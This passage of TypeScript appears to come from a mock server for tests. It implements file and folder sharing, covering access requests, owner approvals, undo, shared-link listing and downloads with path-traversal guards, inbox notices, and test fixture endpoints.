    // one-tap next steps (server/src/files/share-fixes.ts): once, only for the person the offer was made for
    h.runShareFix = (c) => {
      const o = this.stepFixes.get(c.params.id!)
      if (!o || o.userId !== c.user.id) fail('not_found', 404)
      for (const m of this.messages) for (const s of m.steps ?? []) for (const f of s.fixes ?? []) {
        if (f.id !== c.params.id) continue
        if (f.kind === 'share_project') return { state: f.state }
        if (/refuse/i.test(f.file)) fail('forbidden', 403, 'Only the file\'s owner can share it.', undefined, { reason: 'file_share_not_owner' })
        if (f.state === 'open') { f.state = 'done'; f.doneCount = f.kind === 'let_view' ? f.count : f.kind === 'ask_admin' ? 1 : f.count; if (o!.left) f.left = o!.left }
        return { state: f.state, ...(f.doneCount !== undefined ? { doneCount: f.doneCount } : {}), ...(f.left ? { left: f.left } : {}) }
      }
      return fail('not_found', 404)
    }
    h.grantedFileLink = () => ({ id: null })
    h.requestFileAccess = (c) => {
      if (c.user.role === 'guest') fail('forbidden', 403)
      const path = this.fileLinks.get(c.params.id!)
      if (!path || !this.files.has(path)) fail('not_found', 404)
      const ownerId = this.fileOwner(path!)
      const owner = ownerId ? this.users.find((u) => u.id === ownerId) : undefined
      if (owner?.role === 'member' && !this.settings.memberFileShares) fail('forbidden', 403, 'Your team turned off sharing files for members.', undefined, { reason: 'file_request_off' })
      const waiting = this.fileRequests.find((r) => r.path === path && r.userId === c.user.id && r.state === 'pending')
      if (waiting) return { status: 'already', askedAt: waiting.at }
      if (this.fileRequests.filter((r) => r.userId === c.user.id).length >= this.fileRequestLimit) fail('rate_limited', 429, 'You asked too many times today. Try again tomorrow.')
      const r = { id: uuidv7(), linkId: c.params.id!, path: path!, userId: c.user.id, ownerId, note: c.body.message ?? null, at: now(), state: 'pending' as const }
      this.fileRequests.push(r)
      const to = ownerId ? [ownerId] : this.users.filter((u) => u.role === 'owner' || u.role === 'admin').map((u) => u.id)
      for (const id of to) this.note(id, { kind: 'file_share', code: 'file.access_requested', requestId: r.id })
      return { status: 'sent', askedAt: r.at }
    }
    // the Share dialog's "Ask <owner>": a waiting request per person, answered by the owner as any other
    h.askFileShareFor = (c) => {
      if (c.user.role === 'guest') fail('not_found', 404)
      const path = this.fileLinks.get(c.params.id!)
      if (!path || !this.files.has(path)) fail('not_found', 404)
      if (this.canShareFile(path!, c.user)) fail('conflict', 409, 'You can share this file yourself.', undefined, { reason: 'file_request_can_share' })
      const ownerId = this.fileOwner(path!)
      let asked = 0, already = 0
      for (const userId of new Set<string>(c.body.people)) {
        if (userId === c.user.id || !this.users.some((u) => u.id === userId && u.role !== 'guest')) continue
        if (this.fileRequests.some((r) => r.path === path && r.userId === userId && r.state === 'pending')) { already++; continue }
        const r = { id: uuidv7(), linkId: c.params.id!, path: path!, userId, ownerId, note: null, at: now(), state: 'pending' as const }
        this.fileRequests.push(r)
        asked++
        const to = ownerId ? [ownerId] : this.users.filter((u) => u.role === 'owner' || u.role === 'admin').map((u) => u.id)
        for (const id of to) this.note(id, { kind: 'file_share', code: 'file.access_requested', requestId: r.id })
      }
      return { asked, already }
    }
    h.answerFileRequest = (c) => {
      const r = this.fileRequests.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      if (r.state !== 'pending') return { state: r.state }
      if (!this.files.has(r.path)) { r.state = 'closed'; return { state: 'closed' } }
      if (!this.canShareFile(r.path, c.user)) fail('forbidden', 403, 'Only the owner can share this file.', undefined, { reason: 'file_share_not_owner' })
      if (c.body.answer === 'approve') {
        r.state = 'approved'
        const list = this.fileGrants.get(r.path) ?? []
        if (!list.some((x) => x.subjectType === 'user' && x.subjectId === r.userId)) this.fileGrants.set(r.path, [...list, { subjectType: 'user', subjectId: r.userId }])
        this.note(r.userId, { kind: 'file_share', code: 'file.shared', byId: c.user.id, path: r.path, linkId: r.linkId })
      } else {
        r.state = 'declined'
        this.note(r.userId, { kind: 'file_share', code: 'file.access_answered' })
      }
      return { state: r.state }
    }
    const counts = () => {
      const shared = [...this.fileGrants].filter(([, l]) => l.length)
      return { files: shared.length, people: new Set(shared.flatMap(([, l]) => l.map((x) => `${x.subjectType}:${x.subjectId}`))).size }
    }
    h.fileSharesCount = () => counts()
    h.removeAllFileShares = (c) => {
      if (c.user.role !== 'owner') fail('forbidden', 403, undefined, undefined, { reason: 'owner_only' })
      this.fileGrants.clear()
      for (const r of this.fileRequests) if (r.state === 'pending') r.state = 'closed'
      return counts()
    }
    // the move confirm also says how many people have files there by their link (files/shares.ts linkPeopleUnder)
    const baseMove = h.move!
    h.move = async (c) => {
      try {
        return await baseMove(c)
      } catch (e) {
        if (e instanceof Fail && e.params?.reason === 'audience_narrowed') {
          const from: string = c.body.from
          const people = new Set([...this.fileGrants].filter(([p]) => p === from || p.startsWith(from + '/')).flatMap(([, l]) => l.map((x) => `${x.subjectType}:${x.subjectId}`))).size
          if (people) e.params = { ...e.params, linkPeople: people }
        }
        throw e
      }
    }
    // the folder Share dialog: a change that takes access away also says how many people have files there by their
    // link (FolderEditPreview.linkPeople), and its save removes those links when asked (removeFileLinks; the last
    // save's value kept in `lastRemoveFileLinks` for tests: null when the field was not sent)
    const linkPeopleUnder = (folder: string) => new Set([...this.fileGrants].filter(([p]) => folder === '' || p === folder || p.startsWith(folder + '/')).flatMap(([, l]) => l.map((x) => `${x.subjectType}:${x.subjectId}`))).size
    const dropLinksUnder = (folder: string) => { for (const p of [...this.fileGrants.keys()]) if (folder === '' || p === folder || p.startsWith(folder + '/')) this.fileGrants.delete(p) }
    const basePreview = h.previewFolderEdit!
    h.previewFolderEdit = async (c) => {
      const out = (await basePreview(c)) as FolderEditPreview
      const people = out.less > 0 ? linkPeopleUnder(c.body.path) : 0
      return people ? { ...out, linkPeople: people } : out
    }
    const basePut = h.putFolderRules!
    h.putFolderRules = async (c) => {
      const res = await basePut(c)
      this.lastRemoveFileLinks = c.body.removeFileLinks ?? null
      const f = this.folders.find((x) => x.id === c.params.id)
      if (c.body.removeFileLinks === true && f) dropLinksUnder(f.path)
      return res
    }
    const baseCreate = h.createFolder!
    h.createFolder = async (c) => {
      const res = await baseCreate(c)
      this.lastRemoveFileLinks = c.body.removeFileLinks ?? null
      if (c.body.removeFileLinks === true) dropLinksUnder(c.body.path)
      return res
    }
    const baseItem = this.inboxItem.bind(this)
    this.inboxItem = (n) => {
      if (n.kind !== 'file_share') return baseItem(n)
      const base = { id: n.id, eventType: n.code, sourceId: n.id, code: n.code, createdAt: n.createdAt, readAt: n.readAt, chatId: null }
      const nameOf = (id: string | undefined) => (id ? this.users.find((u) => u.id === id)?.name ?? null : null)
      if (n.code === 'file.access_answered') return { ...base, link: null, fileShare: { by: null, name: null, linkId: null } }
      if (n.code === 'file.access_requested') {
        const r = this.fileRequests.find((x) => x.id === n.requestId)
        const viewer = this.users.find((u) => u.id === n.userId)
        const there = !!r && this.files.has(r.path)
        if (!r || !there) return { ...base, link: null, fileShare: { by: r ? nameOf(r.userId) : null, name: null, linkId: null, gone: true as const, ...(r ? { requestId: r.id, state: 'closed' as const } : {}) } }
        return { ...base, link: null, fileShare: { by: nameOf(r.userId), name: r.path.slice(r.path.lastIndexOf('/') + 1), linkId: r.linkId, ...(r.note ? { note: r.note } : {}), requestId: r.id, state: r.state, ...(r.state === 'pending' && viewer && this.canShareFile(r.path, viewer) ? { canAnswer: true as const } : {}) } }
      }
      if (n.batchId) {
        const b = this.fileBatches.get(n.batchId)
        const viewer = this.users.find((u) => u.id === n.userId)
        const open = b && viewer ? b.paths.filter((p) => this.files.has(p) && (this.access(p, viewer) !== 'none' || this.grantedFile(p, viewer))) : []
        if (!open.length) return { ...base, sourceId: `b:${n.batchId}`, link: null, fileShare: { by: nameOf(n.byId), name: null, linkId: null, gone: true as const } }
        return { ...base, sourceId: `b:${n.batchId}`, link: 'file' as const, fileShare: { by: nameOf(n.byId), name: null, linkId: null, count: open.length, batchId: n.batchId } }
      }
      const there = !!n.path && this.files.has(n.path)
      if (!there) return { ...base, link: null, fileShare: { by: nameOf(n.byId), name: null, linkId: null, gone: true as const } }
      return { ...base, link: n.linkId ? 'file' as const : null, fileShare: { by: nameOf(n.byId), name: n.path!.slice(n.path!.lastIndexOf('/') + 1), linkId: n.linkId ?? null } }
    }
    const baseReset = this.reset.bind(this)
    this.reset = (o) => {
      this.fileLinks = new Map()
      this.fileGrants = new Map()
      this.fileCreators = new Map()
      this.fileGrantMeta = new Map()
      this.fileRequests = []
      this.fileRequestLimit = Infinity
      this.lastRemoveFileLinks = null
      this.fileBatches = new Map()
      baseReset(o)
    }
    const baseControl = this.testControl.bind(this)
    this.testControl = async (p, req) => {
      if (p !== '/__test/file-shares') return baseControl(p, req)
      // GET: what the last folder rules save sent as removeFileLinks (null: not sent)
      if (req.method === 'GET') return Response.json({ lastRemoveFileLinks: this.lastRemoveFileLinks })
      const body = (await req.json().catch(() => ({}))) as { off?: boolean; limit?: number; grants?: { path: string; to: string; by: string; at: string; text?: string }[] }
      if (body.off) this.settings = { ...this.settings, memberFileShares: false }
      // Shared with me's fixtures: a file shared by name by `by` at `at` (the file made when missing), with its notice
      for (const g of body.grants ?? []) {
        if (!this.files.has(g.path)) this.putFile(g.path, g.text ?? `# ${g.path.slice(g.path.lastIndexOf('/') + 1)}\n`)
        this.fileGrants.set(g.path, [...(this.fileGrants.get(g.path) ?? []).filter((x) => !(x.subjectType === 'user' && x.subjectId === g.to)), { subjectType: 'user', subjectId: g.to }])
        this.fileGrantMeta.set(`${g.path}\u0000user:${g.to}`, { by: g.by, at: g.at })
        this.note(g.to, { kind: 'file_share', code: 'file.shared', byId: g.by, path: g.path, linkId: this.fileLinkOf(g.path) })
      }
      if (body.limit !== undefined) this.fileRequestLimit = body.limit
      if (!this.files.has('users/olga/notes.md')) {
        for (const d of ['users/bob']) this.files.set(d, { type: 'folder', mtime: now() })
        this.putFile('users/olga/notes.md', '# Notes\n\nQuarter plan, first draft.\n')
        this.putFile('users/olga/draft.md', '# Draft\n')
        this.putFile('users/olga/report.md', '# Report\n')
        this.putFile('secret/budget.md', '# Budget\n')
        this.fileCreators.set('secret/budget.md', 'bob')
        this.fileCreators.set('marketing/plan.md', 'olga')
        this.fileLinks.set(FILE_LINK_OPEN, 'users/olga/notes.md')
        this.fileLinks.set(FILE_LINK_ASK, 'secret/budget.md')
        this.fileGrants.set('users/olga/notes.md', [{ subjectType: 'user', subjectId: 'bob' }])
        const report = this.fileLinkOf('users/olga/report.md')
        const r = { id: uuidv7(), linkId: report, path: 'users/olga/report.md', userId: 'bob', ownerId: 'olga', note: 'For the Monday review, please.', at: now(), state: 'pending' as const }
        this.fileRequests.push(r)
        this.note('olga', { kind: 'file_share', code: 'file.unshared_by_move', byId: 'bob', path: 'users/olga/notes.md', linkId: FILE_LINK_OPEN })
        this.note('olga', { kind: 'file_share', code: 'file.access_answered' })
        this.note('olga', { kind: 'file_share', code: 'file.shared', byId: 'bob', path: 'marketing/plan.md', linkId: this.fileLinkOf('marketing/plan.md') })
        this.note('olga', { kind: 'file_share', code: 'file.access_requested', requestId: r.id })
      }
      return Response.json({ ok: true, open: FILE_LINK_OPEN, ask: FILE_LINK_ASK })
    }
  }

  private installFolderShares() {
    const h = this.handlers
    type Sub = { subjectType: 'user' | 'group'; subjectId: string }
    const key = (x: Sub) => `${x.subjectType}:${x.subjectId}`
    const isFolder = (p: string) => this.files.get(p)?.type === 'folder'
    const base = (p: string) => p.slice(p.lastIndexOf('/') + 1)
    const reaches = (x: Sub, u: User) => u.role !== 'guest' && u.status === 'active' && (x.subjectType === 'user' ? x.subjectId === u.id : x.subjectId === FILE_SHARE_EVERYONE || u.groupIds.includes(x.subjectId))
    /** the folders at or above `p` that can carry a share (users/<id>/<name>/… and deeper), nearest first */
    const above = (p: string, self = true) => {
      const segs = p.split('/')
      const out: string[] = []
      if (segs[0] !== 'users') return out
      for (let n = self ? segs.length : segs.length - 1; n >= 3; n--) out.push(segs.slice(0, n).join('/'))
      return out
    }
    const shared = (p: string) => isFolder(p) && (this.fileGrants.get(p)?.length ?? 0) > 0
    /** the shared folder at or above `p` that lets `u` in (live, not paused), nearest first; null: none */
    const grantFor = (p: string, u: User) => above(p).find((f) => isFolder(f) && !this.folderPaused.has(f) && (this.fileGrants.get(f) ?? []).some((x) => reaches(x, u))) ?? null
    const ownerOf = (p: string) => p.split('/')[1] ?? ''
    const blockOf = (p: string, u: User): FolderShareBlock | null => {
      const segs = p.split('/')
      if (segs[0] !== 'users') return 'team_folder'
      if (segs.length < 3) return 'root'
      if (segs[1] !== u.id || !offersFolderShare(p, u.id)) return 'system_place'
      if (this.projects.some((x) => x.folderPath === p || x.folderPath.startsWith(p + '/') || p.startsWith(x.folderPath + '/'))) return 'project'
      return this.folderBlocks.get(p) ?? null
    }
    const changed = () => this.publish({ type: 'notice', data: { level: 'info', code: 'file_shares_changed', message: '' } })
    const holds = (p: string) => {
      const kids = [...this.files.entries()].filter(([q]) => q.startsWith(p + '/') && !q.slice(p.length + 1).includes('/') && !base(q).startsWith('.'))
      return { files: kids.filter(([, n]) => n.type === 'file').length, folders: kids.filter(([, n]) => n.type === 'folder').length, more: false }
    }
    const ownShares = (p: string) => {
      const rows = [...this.fileGrants].filter(([q, l]) => q.startsWith(p + '/') && l.length && this.files.has(q)).sort(([a], [b]) => a.localeCompare(b))
      if (!rows.length) return undefined
      const people = new Set(rows.flatMap(([, l]) => l.map(key)))
      return { files: rows.filter(([q]) => !isFolder(q)).length, folders: rows.filter(([q]) => isFolder(q)).length, people: people.size, names: rows.slice(0, 5).map(([q]) => ({ name: base(q), folder: isFolder(q) })) }
    }
    const through = (p: string, u: User) => {
      if (ownerOf(p) !== u.id) return {}
      const rows = above(p, false).filter((f) => shared(f) && !this.folderPaused.has(f))
      return rows.length ? { through: rows.slice(0, 8).map((f) => ({ path: f, name: base(f), people: this.fileSharesView(f, u).people })) } : {}
    }
    const view = (p: string, u: User) => {
      const b = this.fileSharesView(p, u)
      if (ownerOf(p) !== u.id || !p.startsWith('users/')) return { path: p, link: null, canShare: false, owner: null, mine: false, teamFile: !p.startsWith('users/'), people: [], kind: 'folder' as const, blocked: 'team_folder' as const }
      const block = blockOf(p, u)
      const off = u.role === 'member' && !this.settings.memberFileShares
      const own = ownShares(p)
      return {
        ...b, kind: 'folder' as const, canShare: !block && !off, ...(off ? { off: true as const } : {}),
        people: block && block !== 'disk' && block !== 'run_active' ? [] : b.people,
        ...(block ? { blocked: block } : {}), ...(this.folderPaused.has(p) && shared(p) ? { paused: true as const } : {}),
        holds: holds(p), ...(own ? { ownShares: own } : {}), ...through(p, u), ...(this.folderWideSaves ? { wideSavesOn: true as const } : {}),
      }
    }
    const saveUndo = (u: User, p: string, grants: Sub[]) => {
      if (!grants.length) return null
      const id = crypto.randomUUID().replace(/-/g, '').slice(0, 22)
      const until = Date.now() + SHARE_UNDO_MS
      this.shareUndos.set(id, { userId: u.id, path: p, grants: grants.map((x) => ({ subjectType: x.subjectType, subjectId: x.subjectId })), until, used: false })
      return { id, until: new Date(until).toISOString() }
    }
    const placeRefusal = (block: FolderShareBlock): never => block === 'disk'
      ? fail('validation', 400, 'Folders can\'t be shared on this server\'s disk. Share the files instead.', undefined, { reason: 'folder_share_disk', block })
      : block === 'run_active'
        ? fail('conflict', 409, 'A dev environment task of yours is running and can write in this folder. Stop it or wait until it ends, then share.', undefined, { reason: 'folder_share_run_active' })
        : fail('validation', 400, 'This folder can\'t be shared.', undefined, { reason: 'folder_share_place', block })

    // ---- the Share dialog's read and save ----
    const baseShares = h.fileShares!
    h.fileShares = (c) => {
      const p = c.query.path!
      if (!isFolder(p)) {
        const r = baseShares(c) as ReturnType<MockServer['fileSharesView']>
        return { ...r, ...through(p, c.user) }
      }
      if (this.access(p, c.user) === 'none') fail('not_found', 404)
      return view(p, c.user)
    }
    const basePut = h.putFileShares!
    h.putFileShares = (c) => {
      const p: string = c.body.path
      const add = (c.body.add ?? []) as Sub[]
      const remove = (c.body.remove ?? []) as Sub[]
      if (!isFolder(p)) {
        // a file: Stop takes everyone off, and a removal answers its undo (the owner's, whatever the team switch says)
        const held = [...(this.fileGrants.get(p) ?? [])]
        const gone = c.body.stop ? held : held.filter((x) => remove.some((y) => key(y) === key(x)))
        if (!add.length && gone.length && this.fileOwner(p) === c.user.id) {
          this.fileGrants.set(p, held.filter((x) => !gone.some((y) => key(y) === key(x))))
          changed()
          return { ...this.fileSharesView(p, c.user), ...through(p, c.user), undo: saveUndo(c.user, p, gone)! }
        }
        const r = basePut({ ...c, body: { ...c.body, stop: undefined } }) as ReturnType<MockServer['fileSharesView']>
        changed()
        const u = gone.length ? saveUndo(c.user, p, gone) : null
        return { ...r, ...through(p, c.user), ...(u ? { undo: u } : {}) }
      }
      if (this.access(p, c.user) === 'none') fail('not_found', 404)
      if (!p.startsWith('users/')) fail('validation', 400, 'This is a folder.', undefined, { reason: 'is_folder' })
      if (ownerOf(p) !== c.user.id) fail('forbidden', 403, 'Only the owner can share this folder.', undefined, { reason: 'file_share_not_owner' })
      const block = blockOf(p, c.user)
      if (c.body.resume) {
        if (block && block !== 'run_active') placeRefusal(block)
        this.folderPaused.delete(p)
        changed()
        return view(p, c.user)
      }
      const held = [...(this.fileGrants.get(p) ?? [])]
      if (!add.length) {
        const gone = c.body.stop ? held : held.filter((x) => remove.some((y) => key(y) === key(x)))
        if (!gone.length) return view(p, c.user)
        this.fileGrants.set(p, held.filter((x) => !gone.some((y) => key(y) === key(x))))
        changed()
        return { ...view(p, c.user), undo: saveUndo(c.user, p, gone)! }
      }
      if (block) placeRefusal(block)
      if (c.user.role === 'member' && !this.settings.memberFileShares) fail('forbidden', 403, 'Your team turned off sharing files for members.', undefined, { reason: 'file_shares_off' })
      if (this.folderPaused.has(p) && held.length) fail('conflict', 409, 'Sharing of this folder is paused. The folder on the server is not the one you shared. Resume it to share it again.', undefined, { reason: 'folder_share_paused' })
      for (const x of add) {
        const u = x.subjectType === 'user' ? this.users.find((y) => y.id === x.subjectId) : null
        if (x.subjectType === 'user' && (!u || u.role === 'guest' || u.id === c.user.id)) fail('validation', 400, 'You can\'t share with that person.', undefined, { reason: 'unknown_subject' })
        if (x.subjectType === 'group' && x.subjectId !== FILE_SHARE_EVERYONE && (!this.groups.some((g) => g.id === x.subjectId) || (c.user.role === 'member' && !c.user.groupIds.includes(x.subjectId)))) fail('validation', 400, 'You can\'t share with that group.', undefined, { reason: 'unknown_subject' })
      }
      const before = new Set(this.users.filter((u) => grantFor(p, u)).map((u) => u.id))
      const fresh = add.filter((x) => !held.some((y) => key(y) === key(x)))
      if (held.length + fresh.length > FILE_SHARE_MAX) fail('validation', 400, `A folder can be shared with at most ${FILE_SHARE_MAX} people and groups.`, undefined, { reason: 'file_share_full' })
      const gone = held.filter((x) => remove.some((y) => key(y) === key(x)))
      this.fileGrants.set(p, [...held.filter((x) => !gone.includes(x)), ...fresh])
      for (const x of fresh) this.fileGrantMeta.set(`${p}\u0000${key(x)}`, { by: c.user.id, at: now() })
      const linkId = this.fileLinkOf(p)
      for (const u of this.users) if (u.id !== c.user.id && !before.has(u.id) && grantFor(p, u)) this.note(u.id, { kind: 'file_share', code: 'file.shared', byId: c.user.id, path: p, linkId, folder: 'shared' })
      changed()
      const undo = saveUndo(c.user, p, gone)
      return { ...view(p, c.user), ...(undo ? { undo } : {}) }
    }
    h.undoFileShares = (c) => {
      const s = this.shareUndos.get(c.body.id)
      if (!s || s.userId !== c.user.id || s.used || s.until < Date.now() || !this.files.has(s.path)) fail('not_found', 404)
      s!.used = true
      const held = [...(this.fileGrants.get(s!.path) ?? [])]
      let restored = 0, skipped = 0
      for (const x of s!.grants) {
        const ok = x.subjectType === 'user' ? this.users.some((u) => u.id === x.subjectId && u.status === 'active' && u.role !== 'guest') : x.subjectId === FILE_SHARE_EVERYONE || this.groups.some((g) => g.id === x.subjectId)
        if (!ok || held.some((y) => key(y) === key(x))) { skipped++; continue }
        held.push(x)
        restored++
      }
      this.fileGrants.set(s!.path, held)
      changed()
      const v = isFolder(s!.path) ? view(s!.path, c.user) : { ...this.fileSharesView(s!.path, c.user), ...through(s!.path, c.user) }
      return { ...v, restored, skipped }
    }
    const baseLink = h.fileLink!
    h.fileLink = (c) => {
      const p: string = c.body.path
      if (!isFolder(p) || ownerOf(p) !== c.user.id || !p.startsWith('users/')) return baseLink(c)
      const block = blockOf(p, c.user)
      if (block) placeRefusal(block)
      const id = this.fileLinkOf(p)
      return { id, url: fileLinkUrl(id) }
    }

    // ---- the link page, its listing, entry and download ----
    /** the path inside a shared folder: names only, never '.', '..', hidden or empty (as share-places.ts childSegs) */
    const inside = (root: string, sub: unknown): string | null => {
      if (typeof sub !== 'string') return null
      if (sub === '') return root
      const names = sub.split('/')
      if (names.some((n) => n === '' || n === '.' || n === '..' || n.startsWith('.') || n.includes('\\'))) return null
      return `${root}/${sub}`
    }
    /** the shared folder `id` opens `sub` for `u`: by its owner, or a live, unpaused share at or above it */
    const openChild = (id: string, sub: unknown, u: User): { root: string; p: string } | null => {
      const root = this.fileLinks.get(id)
      if (!root || !isFolder(root) || u.role === 'guest') return null
      if (this.folderPaused.has(root)) return null
      const p = inside(root, sub)
      if (!p || !this.files.has(p)) return null
      if (ownerOf(root) === u.id) return { root, p }
      return grantFor(p, u) && above(p).includes(root) ? { root, p } : null
    }
    const baseShared = h.sharedFile!
    h.sharedFile = (c) => {
      const root = this.fileLinks.get(c.params.id!)
      if (!root || !isFolder(root)) return baseShared(c)
      if (c.user.role === 'guest') fail('forbidden', 403)
      if (openChild(c.params.id!, '', c.user)) {
        for (const x of this.inbox) if (x.userId === c.user.id && x.kind === 'file_share' && x.code === 'file.shared' && x.linkId === c.params.id && !x.readAt) x.readAt = now()
        const via = grantFor(root, c.user)
        const meta = via ? (this.fileGrants.get(via) ?? []).filter((x) => reaches(x, c.user)).map((x) => this.fileGrantMeta.get(`${via}\u0000${key(x)}`)).find(Boolean) : null
        const mine = ownerOf(root) === c.user.id
        return { status: 'open', kind: 'folder', name: base(root), sharedBy: mine ? null : this.users.find((u) => u.id === (meta?.by ?? ownerOf(root)))?.name ?? null, mine }
      }
      const owner = this.users.find((u) => u.id === ownerOf(root))
      const waiting = this.fileRequests.find((r) => r.path === root && r.userId === c.user.id && r.state === 'pending')
      const canAsk = !this.folderPaused.has(root) && !!owner && !(owner.role === 'member' && !this.settings.memberFileShares)
      return { status: 'no_access', canAsk, askedAt: waiting?.at ?? null }
    }
    h.sharedFolderList = (c) => {
      const o = openChild(c.params.id!, c.query.sub ?? '', c.user)
      if (!o || !isFolder(o.p)) fail('not_found', 404)
      const { root, p } = o!
      const items = [...this.files.entries()]
        .filter(([q]) => q.startsWith(p + '/') && !q.slice(p.length + 1).includes('/') && !base(q).startsWith('.'))
        // an artifact: its viewer id; a confidential one never shown to the folder's readers (files/folder-shares.ts list)
        .flatMap(([q, n]) => {
          const art = n.type === 'file' ? this.artifactDocs.find((d) => d.path === q) : undefined
          if (art?.confidential && ownerOf(root) !== c.user.id) return []
          return [{ name: base(q), dir: n.type === 'folder', size: n.type === 'file' ? n.data!.byteLength : null, modifiedAt: n.mtime, mime: n.type === 'file' ? mimeOf(q) ?? null : null, ...(art ? { artifact: art.id } : {}) }]
        })
        .sort((a, b) => (a.dir !== b.dir ? (a.dir ? -1 : 1) : a.name.localeCompare(b.name)))
      return { crumbs: [base(root), ...(p === root ? [] : p.slice(root.length + 1).split('/'))], items, next: null }
    }
    h.sharedFolderEntry = (c) => {
      const o = openChild(c.params.id!, c.query.sub, c.user)
      const n = o ? this.files.get(o.p) : undefined
      if (!o || !n || n.type !== 'file') fail('not_found', 404)
      const art = this.artifactDocs.find((d) => d.path === o!.p)
      if (art?.confidential && ownerOf(o!.root) !== c.user.id) fail('not_found', 404)
      return { name: base(o!.p), size: n!.data!.byteLength, mime: mimeOf(o!.p) ?? null, ...(art ? { artifact: art.id } : {}) }
    }
    const baseDownload = h.sharedFileDownload!
    h.sharedFileDownload = (c) => {
      const root = this.fileLinks.get(c.params.id!)
      if (!root || !isFolder(root)) {
        if (c.query.sub !== undefined) fail('not_found', 404)
        return baseDownload(c)
      }
      const o = openChild(c.params.id!, c.query.sub, c.user)
      const n = o ? this.files.get(o.p) : undefined
      if (!o || !n || n.type !== 'file' || !c.query.sub) fail('not_found', 404)
      const name = base(o!.p)
      return new Response(n!.data! as unknown as BodyInit, { headers: { 'content-type': mimeOf(o!.p) ?? 'application/octet-stream', 'content-length': String(n!.data!.byteLength), 'content-disposition': `${c.query.disposition === 'inline' ? 'inline' : 'attachment'}; filename*=UTF-8''${encodeURIComponent(name)}`, 'x-content-type-options': 'nosniff', 'content-security-policy': "sandbox; default-src 'none'" } })
    }
    const baseAsk = h.requestFileAccess!
    h.requestFileAccess = (c) => {
      const root = this.fileLinks.get(c.params.id!)
      if (root && isFolder(root) && this.folderPaused.has(root)) fail('forbidden', 403, undefined, undefined, { reason: 'file_request_off' })
      return baseAsk(c)
    }

    // ---- Shared with me, the Files listing's marks, the counts ----
    const baseMine = h.sharedWithMe!
    h.sharedWithMe = async (c) => {
      const r = (await baseMine(c)) as { items: { linkId: string; name: string; sharedBy: string | null; sharedAt: string; kind?: 'folder' }[]; next: string | null }
      const files = r.items.filter((i) => !isFolder(this.fileLinks.get(i.linkId) ?? ''))
      const folders = [...this.fileGrants.keys()].filter((p) => isFolder(p) && ownerOf(p) !== c.user.id && !this.folderPaused.has(p) && (this.fileGrants.get(p) ?? []).some((x) => reaches(x, c.user))).map((p) => {
        const g = (this.fileGrants.get(p) ?? []).filter((x) => reaches(x, c.user)).map((x) => this.fileGrantMeta.get(`${p}\u0000${key(x)}`) ?? { by: ownerOf(p), at: '2026-11-01T09:00:00.000Z' }).sort((a, b) => b.at.localeCompare(a.at))[0]!
        return { linkId: this.fileLinkOf(p), name: base(p), sharedBy: this.users.find((u) => u.id === g.by)?.name ?? null, sharedAt: g.at, kind: 'folder' as const }
      })
      return { items: [...folders, ...files].sort((a, b) => b.sharedAt.localeCompare(a.sharedAt)), next: r.next }
    }
    const baseTree = h.tree!
    h.tree = async (c) => {
      const r = (await baseTree(c)) as TreeResponse
      const p = r.path
      if (!p.startsWith(`users/${c.user.id}`)) return r
      const covered = above(p).some((f) => shared(f) && !this.folderPaused.has(f))
      return { ...r, entries: r.entries.map((e) => ((this.fileGrants.get(e.path)?.length ?? 0) > 0 ? { ...e, shared: 'own' as const } : covered ? { ...e, shared: 'through' as const } : e)) }
    }
    // like server/src/team-files/service.ts move (askWiden): into a folder of the mover's own that they share, from a place
    // its people could not open, is asked first (409 audience_widened with how many more people)
    const baseMove = h.move!
    h.move = (c) => {
      const to: string = c.body.to
      if (c.body.askWiden && !c.body.confirm && ownerOf(to) === c.user.id && to.startsWith('users/')) {
        const added = this.users.filter((u) => u.id !== c.user.id && grantFor(parentOf(to), u) !== null && grantFor(c.body.from, u) === null).length
        if (added > 0) throw new Fail('conflict', 409, undefined, undefined, { reason: 'audience_widened', viewersAdded: added })
      }
      return baseMove(c)
    }
    h.fileSharesCount = () => {
      const rows = [...this.fileGrants].filter(([p, l]) => l.length && this.files.has(p))
      return { files: rows.filter(([p]) => !isFolder(p)).length, people: new Set(rows.flatMap(([, l]) => l.map(key))).size, folders: rows.filter(([p]) => isFolder(p)).length }
    }
    const baseRemoveAll = h.removeAllFileShares!
    h.removeAllFileShares = (c) => {
      baseRemoveAll(c)
      this.shareUndos.clear()
      changed()
      return h.fileSharesCount!(c)
    }

    // ---- notices: a folder shared with me; to its owner, paused ----
    const baseItem = this.inboxItem.bind(this)
    this.inboxItem = (n) => {
      const item = baseItem(n)
      const folder = (n as { folder?: 'shared' | 'paused' | 'ended' }).folder
      if (n.kind !== 'file_share' || !folder || !item.fileShare || item.fileShare.gone) return item
      if (folder === 'paused' && !this.folderPaused.has(n.path ?? '')) return { ...item, link: null, fileShare: { by: null, name: null, linkId: null, gone: true as const } }
      return { ...item, ...(folder === 'ended' ? { link: null } : {}), fileShare: { ...item.fileShare, ...(folder !== 'shared' ? { by: null } : {}), folder } }
    }
    const baseMe = this.me.bind(this)
    this.me = (u, sid) => {
      const m = baseMe(u, sid)
      // always true, as on the server (kept for builds from before; the web does not read it)
      return { ...m, server: { ...m.server, folderShares: true as const } }
    }
    const baseReset = this.reset.bind(this)
    this.reset = (o) => {
      this.folderPaused = new Set()
      this.folderBlocks = new Map()
      this.folderWideSaves = false
      this.shareUndos = new Map()
      baseReset(o)
    }
    const baseControl = this.testControl.bind(this)
    this.testControl = async (p, req) => {
      if (p !== '/__test/folder-shares') return baseControl(p, req)
      const body = (await req.json().catch(() => ({}))) as { world?: boolean; paused?: string[]; blocked?: Record<string, FolderShareBlock>; wide?: boolean; undoExpired?: boolean; grants?: { path: string; to: Sub; by: string; at?: string }[] }
      if (body.wide !== undefined) this.folderWideSaves = body.wide
      for (const [k, v] of Object.entries(body.blocked ?? {})) this.folderBlocks.set(k, v)
      if (body.undoExpired) for (const s of this.shareUndos.values()) s.until = 0
      if (body.world) {
        for (const d of ['users/bob', 'users/bob/Work', 'users/bob/Work/Q4', 'users/bob/Drafts', 'users/bob/downloads']) this.files.set(d, { type: 'folder', mtime: '2026-11-12T09:00:00.000Z' })
        this.putFile('users/bob/Work/Plan.md', '# Plan\n\nWhat we ship in Q4.\n')
        this.putFile('users/bob/Work/Budget.csv', 'item,amount\nads,1200\ntools,300\n')
        this.putFile('users/bob/Work/.hidden-notes.md', 'only Bob\n')
        this.putFile('users/bob/Work/Q4/Notes.md', '# Q4 notes\n\nKick-off on Monday.\n')
        this.putFile('users/bob/Drafts/Idea.md', '# Idea\n')
        this.putFile('users/bob/downloads/report.pdf', '%PDF-1.4\n')
      }
      // a share made before (no notice): `to` on the folder at `path`, by `by`
